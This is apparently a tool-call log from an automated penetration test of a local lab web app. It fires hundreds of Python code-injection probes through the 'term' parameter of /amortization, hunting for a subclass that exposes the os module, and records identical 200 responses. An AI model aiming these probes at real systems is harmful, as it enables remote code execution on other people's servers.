# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpPk97cNjsDWuT8QCxnXkXijVn
- **Identifier**: scan_subclasses_os_0_499

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 10
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y
https: auto
include-code: "200"
max-body-size: 60
max-requests: 500
method: GET
packet: "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[{{int(0-499)}}].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 37,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[0].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[0].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1800290551.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[0].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 83,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[1].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[1].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3444452973.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[1].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 93,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[2].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[2].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3985035408.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[2].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 54,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[3].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[3].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-983511790.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[3].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 70,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[4].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[4].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3309574800.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[4].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 60,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[5].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[5].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1460677245.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[5].__init__.__globals__)*1"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 106,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[6].__init__.__globals__)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[6].__init__.__globals__)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:17:59 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u0

... [truncated 644193 tokens, 1646153 bytes and 18802 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

base__.__subclasses__()[44].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 140ms
request #45 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[44].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3800720164.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #46 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[45].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[45].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 88ms
request #46 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[45].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1919357262.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #47 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[46].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[46].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 88ms
request #47 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[46].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3530146875.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #48 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[47].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[47].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 71ms
request #48 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[47].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1039134117.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #49 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[48].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[48].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 57ms
request #49 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[48].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1326925958.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #50 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[49].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[49].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 107ms
request #50 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[49].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1230912586.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #51 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[50].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[50].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 71ms
request #51 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[50].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2730792221.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #52 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[51].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[51].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 80ms
request #52 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[51].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2566969439.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #53 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[52].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[52].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 85ms
request #53 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[52].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3503437532.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #54 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[53].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[53].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 90ms
request #54 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[53].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2715635869.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #55 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[54].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[54].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 62ms
request #55 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[54].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1081977090.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #56 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[55].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[55].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 86ms
request #56 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[55].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-572683693.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #57 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[56].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[56].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 65ms
request #57 packet (preview):
